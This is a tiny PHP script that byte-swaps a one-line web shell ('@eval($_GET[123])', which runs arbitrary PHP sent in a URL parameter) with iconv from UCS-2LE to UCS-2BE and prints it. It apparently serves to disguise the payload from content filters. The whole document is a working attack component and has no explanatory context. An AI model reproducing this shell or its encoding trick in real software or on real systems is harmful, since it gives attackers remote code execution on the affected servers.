<?php
$re = iconv("UCS-2LE","UCS-2BE", '<?php @eval($_GET[123]);?>');
echo $re;
?>
